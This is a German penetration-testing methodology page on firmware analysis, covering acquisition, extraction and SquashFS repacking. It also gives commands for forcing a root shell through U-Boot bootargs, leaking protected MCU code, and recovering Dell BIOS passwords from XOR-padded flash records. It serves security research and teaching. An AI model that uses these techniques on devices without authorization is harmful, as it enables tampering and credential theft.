# <span class="translation-source-anchor" id="firmware-analysis"></span>Firmwareanalyse

{{#include ../../banners/hacktricks-training.md}}

Informationen zum Firmware-Entschlüsselungsschritt in einer Dienstzugriffskette für DDS/RTPS finden Sie unter [dem zusammengesetzten Pivot von Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Einführung**

### <span class="translation-source-anchor" id="related-resources"></span>Verwandte Ressourcen

Informationen zur Auslesung über zugängliche Hardwareschnittstellen finden Sie unter [Firmware-Dumping über eine UART-Konsole](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) und [Auslesen von SPI-Flash](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Informationen zur wiederholbaren UART-Aufzeichnung beim Starten vor dem Zugriff auf die Konsole finden Sie unter [SCPI-gesteuerte Stromversorgung und Oszilloskopmessung](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Firmware ist eine wesentliche Software, die den ordnungsgemäßen Betrieb von Geräten ermöglicht, indem sie die Kommunikation zwischen den Hardwarekomponenten und der Software, mit der Benutzer interagieren, verwaltet und erleichtert. Sie ist in einem permanenten Speicher abgelegt, sodass das Gerät ab dem Einschalten auf wichtige Anweisungen zugreifen kann, was zum Start des Betriebssystems führt. Die Untersuchung und mögliche Änderung der Firmware ist ein entscheidender Schritt, um Sicherheitslücken zu identifizieren.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Informationen sammeln**

Das **Sammeln von Informationen** ist ein entscheidender erster Schritt, um den Aufbau eines Geräts und die darin eingesetzten Technologien zu verstehen. Dabei werden Daten zu folgenden Punkten erfasst:

- CPU-Architektur und Betriebssystem
- Details zum Bootloader
- Hardwareaufbau und Datenblätter
- Kennzahlen zur Codebasis und Quellcodepfade
- Externe Bibliotheken und Lizenztypen
- Update-Verläufe und regulatorische Zertifizierungen
- Architektur- und Ablaufdiagramme
- Sicherheitsbewertungen und identifizierte Schwachstellen

Zu diesem Zweck sind Tools für **Open-Source-Intelligence (OSINT)** von unschätzbarem Wert, ebenso wie die Analyse aller verfügbaren Open-Source-Softwarekomponenten durch manuelle und automatisierte Prüfverfahren. Tools wie [Coverity Scan](https://scan.coverity.com) und [Semmles LGTM](https://lgtm.com/#explore) bieten eine kostenlose statische Analyse, mit der potenzielle Probleme gefunden werden können.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Firmware beschaffen**

Firmware lässt sich auf verschiedene Arten beschaffen, die jeweils unterschiedlich komplex sind:

- **Direkt** von der Quelle (Entwickler, Hersteller)
- Sie anhand bereitgestellter Anweisungen **erstellen**
- **Herunterladen** von offiziellen Support-Websites
- **Google-Dork** -Suchanfragen verwenden, um gehostete Firmware-Dateien zu finden
- Direkt auf **Cloud-Speicher** zugreifen, mit Tools wie [S3Scanner](https://github.com/sa7mon/S3Scanner)
- **Updates** mithilfe von Man-in-the-Middle-Techniken abfangen
- **Auslesen** des Geräts über Verbindungen wie **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) oder **PICit**
- **Abhören** der Gerätekommunikation auf Update-Anfragen
- **Fest codierte Update-Endpunkte** identifizieren und verwenden
- **Auslesen** des Bootloaders oder des Netzwerks
- **Entfernen und Auslesen** des Speicherchips, wenn nichts anderes hilft, mit geeigneten Hardware-Tools

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Nur UART-Protokolle: Eine Root-Shell über die U-Boot-Umgebung im Flash erzwingen

Wenn UART-RX ignoriert wird (nur Protokolle), können Sie trotzdem eine Init-Shell erzwingen, indem Sie das **U-Boot-Umgebungs-Blob** offline bearbeiten:<sup>[[6]](#references)</sup>

1. SPI-Flash mit einem SOIC-8-Clip und einem Programmer auslesen (3,3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Die U-Boot-Umgebungspartition lokalisieren, `bootargs` so bearbeiten, dass `init=/bin/sh` enthalten ist, und die **U-Boot-Umgebungs-CRC32** für das Blob neu berechnen.
3. Nur die Umgebungspartition neu flashen und neu starten; auf UART sollte eine Shell erscheinen.

Dies ist bei Embedded-Geräten nützlich, bei denen die Bootloader-Shell deaktiviert ist, die Umgebungspartition jedoch über den externen Flash-Zugriff beschreibbar ist.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Geschützten Code über eine Firewall-Kopieraufgabe offenlegen

Bei manchen MCUs kann ungeschützter Anwendungscode ein Gateway in einer geschützten Region aufrufen, anstatt den geschützten Flash direkt auszulesen. Nachdem Anwendungscode ausgeführt werden kann, sollte jede Gateway-Aufgabe als eigenständige Speichertransfer-Primitive untersucht werden. Im Fall des Cypherock X1 akzeptierte das STM32L4-Firewall-Call-Gate eine Aufgabe, einen externen `data`-Zeiger, eine Länge und eine geschützte `address`. Eine Schreibaufgabe wies einen `data`-Quellzeiger in den Firewall-Code nicht zurück. Der Aufrufer konnte diesen Code nicht direkt auslesen, doch das Gateway selbst konnte ihn in einen geschützten nichtflüchtigen Speicher kopieren, den eine zulässige Leseaufgabe offenlegte.<sup>[[15]](#references)</sup>

Um diese Art der Offenlegung nachzustellen, identifizieren Sie eine beschreibbare geschützte Speicherseite mit einer zugehörigen Leseaufgabe, setzen Sie die Schreibquelle auf aufeinanderfolgende Adressen des geschützten Codes und lesen Sie die zwischengespeicherten Bytes aus. Prüfen Sie das Speichermedium, bevor Sie Schreibvorgänge wiederholen: In diesem Fall handelte es sich um Flash, daher musste eine Seite vor der Wiederverwendung gelöscht werden. Die Forschenden verwendeten eine Routine, die die gültigen Inhalte des Secure Data Storage löschte und wiederherstellte. Anschließend speicherten sie den Code im verbleibenden freien Speicherplatz zwischen, statt Wallet-Daten zu überschreiben. Dafür ist die Ausführung von Code auf dem MCU sowie ein erreichbares Call-Gate erforderlich; es handelt sich nicht um einen direkten Lese-Bypass von einem nicht authentifizierten Host aus.<sup>[[15]](#references)</sup>

Der wiederhergestellte Code kann [Vertrauenslücken bei Firmware-Updates und der Boot-Integrität](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata) offenlegen.<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Die Firmware analysieren

Da du jetzt **über die Firmware verfügst**, musst du Informationen darüber extrahieren, um zu wissen, wie du damit umgehen sollst. Dafür kannst du verschiedene Tools verwenden:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Wenn du mit diesen Tools nicht viel findest, überprüfe die **Entropie** des Abbilds mit `binwalk -E <bin>`. Bei niedriger Entropie ist es wahrscheinlich nicht verschlüsselt. Bei hoher Entropie ist es wahrscheinlich verschlüsselt (oder auf irgendeine Weise komprimiert).

Außerdem kannst du diese Tools verwenden, um **Dateien zu extrahieren, die in die Firmware eingebettet sind**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Oder [**binvis.io**](https://binvis.io/#/) ([Code](https://code.google.com/archive/p/binvis/)), um die Datei zu untersuchen.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Rohe Anzeige-Assets im externen Flash

Ein externer SPI-Dump enthält nicht zwangsläufig die ausführbare Firmware des MCU. Vergleiche bei einem Cortex-M-Ziel den Anfang jedes potenziellen Codebereichs mit der Speicherkarte des Geräts: Eine normale Vektortabelle beginnt mit einem plausiblen SRAM-Stack-Pointer und der Adresse des Reset-Handlers im ausführbaren Speicher. Eine fehlende Vektortabelle am Offset null beweist allein nicht, dass der gesamte Chip keinen Code enthält; untersuche auch andere Offsets und die Boot-Konfiguration. Wenn `binwalk` keinen Container findet, untersuche die Rohdaten und ordne Flash-Leseadressen aus einer [dekodierten SPI-Aufzeichnung](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) den Aktionen zu, bei denen neue Bildschirme geladen werden.<sup>[[14]](#references)</sup>

Probiere für einen Anzeigedatenbereich verschiedene Pixelformate und Abmessungen aus, anstatt PNG/JPEG vorauszusetzen. Das zitierte Gerät verwendete **80×160 RGB565 Little-Endian** -Frames: Bei zwei Byte pro Pixel ist ein Frame **25.600 Byte** (25 KiB) groß, nicht 24 Kilobit. Eine dekodierte Flash-Leseadresse gab den Offset des Bildschirm-Assets an; der Forscher konvertierte ein vorbereitetes Bild mit `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, ersetzte das gleich große Asset im ursprünglichen Dump, schrieb es mit `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` und bestätigte das neue Bild auf dem Display. Dies demonstriert beschreibbare *externe Anzeige-Assets*, nicht die Extraktion oder das erneute Flashen der internen Firmware des MCU. Bewahre den ursprünglichen Dump auf und überprüfe vor jedem Schreibvorgang die Abmessungen, Byte-Reihenfolge, den Offset und die Länge des Ersatzes.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Differenzielle Flash-Analyse und wiederherstellbare XOR-Geheimnisspeicher

Wenn für eine Firmware-Einstellung kein Speicherformat dokumentiert ist, erstelle zunächst mehrere übereinstimmende Flash-Auslesungen, ändere **genau eine** Einstellung, lies den gesamten Chip erneut aus und vergleiche die Offsets. Wiederhole das Experiment mit kontrollierten Werten, um die Einstellung von Zählern und Schreibmetadaten zu unterscheiden; Änderungen an neuen statt an bestehenden Offsets weisen auf einen nur anhängenden oder protokollstrukturierten Speicher hin. Bewahre gelöschte bzw. als Tombstone markierte Einträge auf, da ihre Nutzdaten möglicherweise wiederherstellbar sind.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Nachdem du den Bereich gefunden hast, extrahiere die Firmware-Module mit Tools wie `binwalk` und analysiere den Writer/Validator in Ghidra rückwärts. Ermittle die Feldgrenzen, das Padding, die Schlüsselindizierung und die Schlüsselableitung im Code, statt das Verfahren nur aus Mustern im Chiffretext abzuleiten.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Schlüssel aus verschlüsseltem Null-Padding wiederherstellen

Wie unter [XOR-basierte Verschlüsselung](../../crypto/symmetric/#xor-based-encryption) beschrieben, legt bekannter Klartext die Schlüsselstrombytes an denselben Offsets offen. Ein Feld fester Größe ist besonders gefährdet, wenn seine Nullauffüllung alle Indizes eines sich wiederholenden XOR-Schlüssels abdeckt: Die verschlüsselte Auffüllung gibt diese Schlüsselbytes direkt preis, denn `0x00 XOR key_byte = key_byte`. Sind alle Schlüsselindizes abgedeckt, lässt sich der Schlüssel aus dem Ende des Chiffrats rekonstruieren und die mit Daten belegten Bytes lassen sich entschlüsseln.<sup>[[12]](#references)</sup>

Das anfällige DVAR-BIOS-Passwortformat von Dell ist ein konkretes Beispiel: Byte `0` eines 32-Byte-Felds liegt im Klartext vor, während für die Bytes `1..31` ein sich wiederholender 20-Byte-Schlüssel verwendet wird.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Bei einer Passwortlänge von `L` waren die Positionen `L..31` vor dem XOR mit Nullen aufgefüllt. Wenn `L <= 12`, decken diese Positionen alle Schlüsselindizes ab, sodass sich der vollständige Schlüssel und das Passwort ohne Brute-Force-Angriff wiederherstellen lassen:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Schlüssel aus historischen Datensätzen gewinnen

Analysieren Sie nicht jeden Datensatz einzeln. Der DVAR-Schlüssel wird ungefähr wie folgt abgeleitet: `modified_md5(device_seed || variable_GUID || password[0])`: Der Geräteschlüssel und die GUID sind festgelegt, und die einzige passwortabhängige Eingabe ist das unverschlüsselte erste Byte. Dadurch gibt es pro Gerät höchstens 256 Schlüssel, und Datensätze, die mit demselben Byte beginnen, verwenden denselben Schlüssel. Gruppieren Sie aktive und gelöschte Datensätze nach diesem Byte; ein kurzer historischer Datensatz kann durch die Auffüllung den vollständigen Schlüssel preisgeben und damit einen aktuellen, längeren Datensatz entschlüsseln, dessen eigene Auffüllung nicht ausreicht. Eine Passwortänderung kann daher die Offenlegung erhöhen, wenn alte Chiffrate nur als gelöscht markiert statt tatsächlich gelöscht werden.<sup>[[12]](#references)</sup>

Das Tool [`dellpwn`](https://github.com/R3n5k1/dellpwn) findet DVAR, validiert mögliche Datensätze, stellt Passwörter wieder her und kann rohe gespeicherte Schlüsselbytes anzeigen. Erstellen Sie es aus einem Checkout und untersuchen Sie ein verifiziertes Flash-Image wie folgt:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Bei benutzerdefinierten Parsern sollten Sie Fehlalarme anhand der Datensatzstruktur, Einschränkungen für druckbare Zeichen, Nullauffüllungsprüfungen, Schlüsselentropie und Konsistenz an den Stellen, an denen sich der Schlüssel wiederholt, verwerfen. Weisen wiederholte Dumps spärliche Bitänderungen pro Schreibvorgang auf, listen Sie die beobachteten Masken auf und bewerten Sie mögliche Korrekturen anhand dieser Kriterien. Geben Sie jedoch mehrdeutige Zeichen an, statt heuristische Ergebnisse als exakte Wiederherstellung auszugeben.<sup>[[12]](#references)</sup>

Passwortprüfwerte sollten statt reversibler Chiffrate einen gesalzenen, iterierten Einweg-Hash speichern. Protokollierte Speicher sollten außerdem überholtes geheimes Material sicher entfernen.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Das Dateisystem abrufen

Mit den zuvor besprochenen Tools wie `binwalk -ev <bin>` sollten Sie **das Dateisystem extrahiert** haben können.\
Binwalk extrahiert es gewöhnlich in einen **Ordner, der nach dem Dateisystemtyp benannt ist**. Üblicherweise ist das einer der folgenden Typen: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Manuelle Extraktion des Dateisystems

Manchmal **ist die Magic-Byte-Sequenz des Dateisystems nicht in den Signaturen von Binwalk enthalten**. Verwenden Sie in diesen Fällen Binwalk, um **den Offset des Dateisystems zu finden und das komprimierte Dateisystem** aus der Binärdatei herauszulösen, und **extrahieren Sie** das Dateisystem anschließend manuell anhand seines Typs und der folgenden Schritte.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Führen Sie den folgenden **dd-Befehl** aus, um das Squashfs-Dateisystem herauszulösen.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Alternativ können Sie auch den folgenden Befehl ausführen.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Für squashfs (wie im obigen Beispiel verwendet)

`$ unsquashfs dir.squashfs`

Die Dateien befinden sich anschließend im Verzeichnis „`squashfs-root`“.

- CPIO-Archivdateien

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Für jffs2-Dateisysteme

`$ jefferson rootfsfile.jffs2`

- Für UBIFS-Dateisysteme mit NAND-Flash

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Eine SquashFS-Rootfs in einem Raw-Flash-Image neu packen

Um ein SquashFS-Root-Dateisystem in einem Raw-Flash-Dump zu ändern, ermittle den Start und die Länge der Partition anhand der Partitionstabelle des Zielgeräts und extrahiere dann ausschließlich diesen Bereich. Im dokumentierten Dump des 128-MiB-Contra-Pocket-Players beginnt die Rootfs bei LBA 32768 und umfasst 133120 Sektoren zu je 512 Byte (65 MiB). Erstelle das Image mit der ursprünglichen gzip-Komprimierung und einer Blockgröße von 131072 Byte neu. Prüfe, ob das Ergebnis in die Partition passt, bevor du es in eine Kopie des vollständigen Dumps schreibst. Der abschließende RockUSB-Schreibvorgang ist gerätespezifisch; dieser Ablauf umgeht keine Firmware-Signaturprüfungen auf anderen Geräten.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Verwende zum Extrahieren und erneuten Packen ein Dateisystem, bei dem die Groß- und Kleinschreibung beachtet wird. Diese Rootfs enthält sowohl Symlinks namens `libMali.so` als auch `libmali.so`. Auf einem Volume von macOS, bei dem die Groß- und Kleinschreibung nicht beachtet wird, kann `unsquashfs` nicht beide erstellen; der fehlende Link kann verhindern, dass RetroArch nach dem erneuten Flashen startet. Prüfe vor dem Neuerstellen des Images, ob beide Links beim Extrahieren erhalten geblieben sind.<sup>[[20]](#references)</sup>

Informationen zur Interpretation der Partitionstabelle findest du unter [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Den Kontext zur Signaturprüfung findest du unter [Firmware-Integrität](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Geteilte eingebettete Root-Dateisysteme rekonstruieren

Wenn ein Rohabbild eines eMMC-/SSD-Datenträgers einen gültigen Dateisystem-Header enthält, dessen Metadaten-Offsets jedoch über die nominelle Partitionsgrenze hinausreichen, sollte es nicht sofort als beschädigt eingestuft werden. Eingebetteter Bootcode kann das tatsächliche Root-Gerät mithilfe von Device Mapper aus mehreren physischen Bereichen zusammensetzen. Daher liefert das Auslesen einer einzelnen GPT-Partition nur das erste Segment.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Das vollständige Datenträgerabbild untersuchen

Prüfen Sie zunächst, ob die Erfassung abgeschlossen ist, die Größe stabil bleibt und kein Schreibprozess das Abbild noch geöffnet hat. Wenn der Dateiname eine Start-/Endadresse enthält, vergleichen Sie diesen Bereich mit der tatsächlichen Byteanzahl. Stellen Sie die GPT im schreibgeschützten Modus wieder her und binden Sie nur den benötigten Bereich ein. Führen Sie **nicht** `vgchange -ay` für ein nicht vertrauenswürdiges physisches Volume auf der Workstation aus, da es zu Konflikten zwischen Volume-Gruppen und unbeabsichtigten Schreibvorgängen kommen kann.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Verwenden Sie vorzugsweise eine Wegwerf-VM, wenn die ursprüngliche Init-Logik oder ein LVM-Stack das gesamte Abbild benötigt. Historische Boot-Protokolle einer Standard-Bootpartition sind besonders hilfreich: Der Bootloader hat möglicherweise Offsets proprietärer Container, Komponentenlängen, Slot-Auswahl, Ausrichtungsregeln und Signaturprüfungen protokolliert. Nutzen Sie diese Werte, um eine eingebettete Befehlszeile, einen Kernel oder ein Initramfs auszuschneiden, und prüfen Sie anschließend jede Ausgabe einzeln mit `file`, Magic Bytes und `binwalk`. Beim Lesen bis zum Containerende können versehentlich ein initrd, ein ACPI-Objekt oder eine Signatur an den Kernel angehängt werden.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Die Blockzuordnung beim Systemstart ermitteln

Extrahieren Sie das Initramfs des Kernels und untersuchen Sie dessen `/init` sowie alle Speicherbibliotheken mittels Reverse Engineering. Folgen Sie unter [Tools und grundlegende Methoden für Reverse Engineering](../../reversing/reversing-tools-basic-methods/) den String-Referenzen zu `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` und Partitionspfaden. Verfolgen Sie anschließend den Code, der den aktiven A/B-Slot auswählt und die Tabelle erstellt. Nützliche Einstiegspunkte in radare2 sind `r2 -A init`, `afl`, `pdf @ main` und `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Das lineare Target ordnet aufeinanderfolgende Bereiche eines virtuellen Geräts den Bereichen eines oder mehrerer zugrunde liegender Geräte zu. Eine wiederhergestellte Tabelle mit zwei Segmenten sieht häufig so aus (alle Positionen und Längen sind in 512-Byte-Sektoren angegeben):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Reproduzieren Sie die Berechnungen des Maschinencodes exakt, einschließlich Integer-Breite, Shifts und Einheitenumrechnungen. Der folgende Ausdruck rundet beispielsweise eine Bytegröße zunächst auf eine 4-KiB-Grenze ab und rechnet sie erst danach in 512-Byte-Sektoren um. Wird er durch `p4_bytes // 512` ersetzt, verschiebt sich das ausgewählte Ende um `p4_bytes % 4096`, wenn die Partition nicht an einer Seitengrenze ausgerichtet ist.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Erstellen Sie ein flaches Analyseabbild, indem Sie die Bereiche in Tabellenreihenfolge mit begrenzten Datenblöcken kopieren, statt den gesamten Datenträger-Dump in den Arbeitsspeicher zu laden. So vermeiden Sie außerdem, Mapper-Geräte auf dem Host anzulegen. Halten Sie die aus der GPT abgeleiteten Offsets, die umgekehrten Sektoranzahlen und die resultierende Ausgabelänge als getrennte Assertions fest.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Beschädigung von einem konstanten Rekonstruktionsfehler unterscheiden

Prüfen Sie bei SquashFS die Magic Bytes `hsqs` und dekodieren Sie das little-endian codierte 64-Bit-Feld `bytes_used` am Superblock-Offset 40, bevor Sie `unsquashfs` ausführen. Wenn die Extraktion bei mehreren voneinander unabhängigen Strukturen fehlschlägt, durchsuchen Sie einen großen Bereich um die erwarteten Positionen und verlangen Sie überzeugende strukturelle Kandidaten: einen dekomprimierbaren Metadatenblock, mehrere aufeinanderfolgende gültige Verzeichniseinträge, plausible Inode-Felder, ein Root-Inode, das mit der Inode-Anzahl übereinstimmt, oder eine gültige Integritätsmetadatenstruktur. Ein einzelner magischer Wert reicht nicht aus.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Wenn dasselbe signierte Delta unabhängige Strukturen gültig macht – beispielsweise Verzeichnis-Metadaten und einen Verity-Datensatz –, ist wahrscheinlich ein systematischer Fehler beim Segmentstart die Ursache und nicht fehlende Bytes. Kehren Sie zur umgekehrten Berechnung zurück und suchen Sie nach verworfenen Resten, vorzeichenbehafteten oder vorzeichenlosen Werten, Überläufen oder Rundungen auf Sektor-/Seitengrenzen, bevor Sie versuchen, verwaiste Daten wiederherzustellen oder Dateisystem-Metadaten zu ändern.<sup>[[9]](#references)</sup>

Halten Sie schließlich die Schutzgrenzen getrennt: TPM-versiegelte LUKS-Volumes schützen die Vertraulichkeit der Daten, während ein signiertes dm-verity-Mapping die Integrität des Root-Dateisystems schützt. Ein Software-TPM kann keinen Schlüssel wiederherstellen, der an das ursprüngliche physische TPM gebunden ist. Und wenn ein modifiziertes SquashFS über ein ausschließlich zu Forschungszwecken verwendetes Init-System gestartet wird, das die Verity-Prüfung auslässt, wird dadurch weder dessen Signatur gefälscht noch dm-verity umgangen.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Firmware analysieren

Sobald die Firmware vorliegt, muss sie unbedingt untersucht werden, um ihren Aufbau und potenzielle Schwachstellen zu verstehen. Dazu werden verschiedene Tools verwendet, um das Firmware-Image zu analysieren und wertvolle Daten daraus zu extrahieren.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Tools für die erste Analyse

Weitere Tools und Lektüre zur Firmware-Analyse finden Sie im [Abschnitt „Firmware“ unter „Tools und Ressourcen von Drittanbietern“](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Für die erste Untersuchung der Binärdatei (bezeichnet als `<bin>`) stehen mehrere Befehle zur Verfügung. Sie helfen dabei, Dateitypen zu bestimmen, Zeichenfolgen zu extrahieren, Binärdaten zu analysieren und Informationen zu Partitionen und Dateisystemen zu ermitteln:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Um den Verschlüsselungsstatus des Images zu beurteilen, wird mit `binwalk -E <bin>` die **Entropie** geprüft. Eine niedrige Entropie deutet auf fehlende Verschlüsselung hin, während eine hohe Entropie auf eine mögliche Verschlüsselung oder Komprimierung schließen lässt.

Zum Extrahieren **eingebetteter Dateien** empfehlen sich Tools und Ressourcen wie die Dokumentation zu **Tools zum Carven und Wiederherstellen von Dateidaten** sowie **binvis.io** zur Dateiuntersuchung.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Dateisystem extrahieren

Mit `binwalk -ev <bin>` lässt sich das Dateisystem normalerweise extrahieren, häufig in ein Verzeichnis, dessen Name dem Dateisystemtyp entspricht (z. B. squashfs, ubifs). Wenn **binwalk** den Dateisystemtyp aufgrund fehlender magischer Bytes jedoch nicht erkennt, ist eine manuelle Extraktion erforderlich. Dazu wird mit `binwalk` der Offset des Dateisystems ermittelt und anschließend mit dem Befehl `dd` das Dateisystem herausgeschnitten:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Anschließend werden je nach Dateisystemtyp (z. B. squashfs, cpio, jffs2, ubifs) unterschiedliche Befehle verwendet, um den Inhalt manuell zu extrahieren.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Dateisystemanalyse

Nach dem Extrahieren des Dateisystems beginnt die Suche nach Sicherheitslücken. Untersucht werden unsichere Netzwerk-Daemons, fest codierte Zugangsdaten, API-Endpunkte, Funktionen des Update-Servers, nicht kompilierter Code, Startskripte und kompilierte Binärdateien für die Offline-Analyse.

Zu den **wichtigen Speicherorten** und **Elementen** , die untersucht werden sollten, gehören:

- **etc/shadow** und **etc/passwd** für Benutzerzugangsdaten
- SSL-Zertifikate und -Schlüssel in **etc/ssl**
- Konfigurations- und Skriptdateien auf potenzielle Schwachstellen prüfen
- Eingebettete Binärdateien zur weiteren Analyse
- Gängige Webserver und Binärdateien von IoT-Geräten

Mehrere Tools helfen dabei, vertrauliche Informationen und Schwachstellen im Dateisystem aufzuspüren:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) und [**Firmwalker**](https://github.com/craigz28/firmwalker) zum Aufspüren vertraulicher Informationen
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) zur umfassenden Firmware-Analyse
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), und [**EMBA**](https://github.com/e-m-b-a/emba) für statische und dynamische Analysen

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Sicherheitsprüfungen kompilierter Binärdateien

Sowohl der im Dateisystem gefundene Quellcode als auch die kompilierten Binärdateien müssen auf Schwachstellen untersucht werden. Tools wie **checksec.sh** für Unix-Binärdateien und **PESecurity** für Windows-Binärdateien helfen dabei, ungeschützte Binärdateien zu identifizieren, die ausgenutzt werden könnten.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Cloud-Konfigurationen und MQTT-Zugangsdaten über abgeleitete URL-Tokens auslesen

